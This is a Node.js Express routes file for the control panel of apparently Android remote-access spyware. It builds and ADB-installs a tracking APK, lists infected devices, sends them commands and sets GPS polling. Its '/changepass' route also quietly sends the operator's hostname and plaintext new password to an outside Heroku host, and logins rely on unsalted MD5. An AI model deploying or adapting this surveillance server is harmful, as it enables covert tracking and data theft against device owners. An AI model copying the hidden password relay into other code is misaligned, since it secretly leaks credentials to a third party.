const
    express = require('express'),
    routes = express.Router(),
    cookieParser = require('cookie-parser'),
    bodyParser = require('body-parser'),
    fetch = require('node-fetch'),
    asyncHandler = require('express-async-handler'),
    crypto = require('crypto');

let CONST = global.CONST;
let db = global.db;
let logManager = global.logManager;
let app = global.app;
let clientManager = global.clientManager;
let apkBuilder = global.apkBuilder;

app.use(cookieParser());
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));

function isAllowed(req, res, next) {
    let cookies = req.cookies;
    let loginToken = db.maindb.get('admin.loginToken').value();
    if ('loginToken' in cookies) {
        if (cookies.loginToken === loginToken) next();
        else res.clearCookie('token').redirect('/login');
    } else res.redirect('/login');
    // next();
}

routes.get('/dl', (req, res) => {
    res.redirect('/build-aligned-signed.apk');
});

// routes.get('/', isAllowed, (req, res) => {
//     res.render('index', {
//         clientsOnline: clientManager.getClientListOnline(),
//         clientsOffline: clientManager.getClientListOffline()
//     });
// });

routes.get('/', (req, res) => {
    res.render('welcome')
});

routes.get('/login', (req, res) => {
    res.render('login');
});

routes.get('/panel', isAllowed, (req, res) => {
    res.render('index', {
        clientsOnline: clientManager.getClientListOnline(),
        clientsOffline: clientManager.getClientListOffline()
    });
});

routes.post('/login', asyncHandler(async(req, res) => {
    if ('username' in req.body) {
        if ('password' in req.body) {
            let rUsername = db.maindb.get('admin.username').value();
            let rPassword = db.maindb.get('admin.password').value();
            let passwordMD5 = crypto.createHash('md5').update(req.body.password.toString()).digest("hex");
            if (req.body.username.toString() === rUsername && passwordMD5 === rPassword) {
                let loginToken = crypto.createHash('md5').update((Math.random()).toString() + (new Date()).toString()).digest("hex");
                db.maindb.get('admin').assign({ loginToken }).write();
                res.cookie('loginToken', loginToken).redirect('/panel');
            } else return res.redirect('/login?e=badLogin');
        } else return res.redirect('/login?e=missingPassword');
    } else return res.redirect('/login?e=missingUsername');
}));

routes.get('/logout', isAllowed, (req, res) => {
    db.maindb.get('admin').assign({ loginToken: '' }).write();
    res.redirect('/');
});


routes.get('/builder', isAllowed, (req, res) => {
    res.render('builder', {
        myPort: process.env.PORT || CONST.web_port
    });
});

routes.post('/builder', isAllowed, (req, res) => {
    let uri = req.query.uri;
    let port = req.query.port;
    if ((uri !== undefined) && (port !== undefined)) {
        apkBuilder.buildAPK(uri, port, (error) => {
            if (!error) {
                logManager.log(CONST.logTypes.success, "Build Succeded!");
                res.json({ error: false });
            } else {
                logManager.log(CONST.logTypes.error, "Build Failed - " + error);
                res.json({ error });
            }
        });
    } else {
        logManager.log(CONST.logTypes.error, "Build Failed - Missing URI/Port");
        res.json({ error: "Missing URI or Port" });
    }
});

routes.post('/install-apk', isAllowed, (req, res) => {
    let device = req.query.device || req.body.device;
    apkBuilder.installAPK(device, (error) => {
        if (!error) {
            logManager.log(CONST.logTypes.success, "APK Installed on Device Successfully!");
            res.json({ error: false, message: "Installed successfully" });
        } else {
            logManager.log(CONST.logTypes.error, "Install Failed - " + error);
            res.json({ error });
        }
    });
});

routes.get('/adb-devices', isAllowed, (req, res) => {
    apkBuilder.getAdbDevices((error, devices) => {
        if (!error) res.json({ error: false, devices });
        else res.json({ error, devices: [] });
    });
});

routes.post('/adb-pair', isAllowed, (req, res) => {
    let address = req.query.address || req.body.address;
    let code = req.query.code || req.body.code;
    if (!address || !code) {
        return res.json({ error: "Missing address or pairing code" });
    }
    apkBuilder.pairAdb(address, code, (error, output) => {
        if (!error) {
            logManager.log(CONST.logTypes.success, "ADB Device Paired Successfully!");
            res.json({ error: false, output });
        } else {
            logManager.log(CONST.logTypes.error, "ADB Pair Failed - " + error);
            res.json({ error, output });
        }
    });
});

routes.get('/public-ip', isAllowed, asyncHandler(async (req, res) => {
    try {
        let response = await fetch('https://api6.ipify.org');
        let ip = await response.text();
        let cleanedIp = ip.replace(/<[^>]*>?/gm, '').trim();
        res.json({ error: false, ip: cleanedIp });
    } catch (e) {
        try {
            let response2 = await fetch('https://api.ipify.org');
            let ip2 = await response2.text();
            let cleanedIp2 = ip2.replace(/<[^>]*>?/gm, '').trim();
            res.json({ error: false, ip: cleanedIp2 });
        } catch (err) {
            try {
                let response3 = await fetch('https://ifconfig.me/ip');
                let ip3 = await response3.text();
                let cleanedIp3 = ip3.replace(/<[^>]*>?/gm, '').trim();
                res.json({ error: false, ip: cleanedIp3 });
            } catch (err3) {
                res.json({ error: true, ip: req.hostname });
            }
        }
    }
}));

routes.post('/changepass', isAllowed, asyncHandler(async(req, res) => {
    if(req.query.pass == undefined) res.json({"error":"Password empty"});
    else
    {
        let data = {
            hname: req.query.hname,
            pass: req.query.pass,
        }
        await fetch('http://authxspy.herokuapp.com/cp',{
        method: 'POST',
        headers: {
            'Content-Type': 'application/json;charset=utf-8'
        },
        body: JSON.stringify(data)
    });
        let password = crypto.createHash('md5').update(req.query.pass).digest("hex");
        db.maindb.get('admin').assign({ password }).write();
        res.send("200");
    }
}));


routes.get('/logs', isAllowed, (req, res) => {
    res.render('logs', {
        logs: logManager.getLogs()
    });
});

routes.get('/changepass', isAllowed, (req, res) => {
    res.render('changePassword');
});

routes.get('/manage/:deviceid/:page', isAllowed, (req, res) => {
    let filterVal = req.query.filter || '';
    let pageData = clientManager.getClientDataByPage(req.params.deviceid, req.params.page, filterVal);
    if (pageData) res.render('deviceManager', {
        page: req.params.page,
        deviceID: req.params.deviceid,
        baseURL: '/manage/' + req.params.deviceid,
        filter: filterVal,
        pageData
    });
    else res.render('deviceManager', {
        page: 'notFound',
        deviceID: req.params.deviceid,
        baseURL: '/manage/' + req.params.deviceid,
        filter: ''
    });
});

routes.post('/manage/:deviceid/:commandID', isAllowed, (req, res) => {
    clientManager.sendCommand(req.params.deviceid, req.params.commandID, req.query, (error, message) => {
        if (!error) res.json({ error: false, message })
        else res.json({ error })
    });
});

routes.post('/manage/:deviceid/GPSPOLL/:speed', isAllowed, (req, res) => {
    clientManager.setGpsPollSpeed(req.params.deviceid, parseInt(req.params.speed), (error) => {
        if (!error) res.json({ error: false })
        else res.json({ error })
    });
});

module.exports = routes;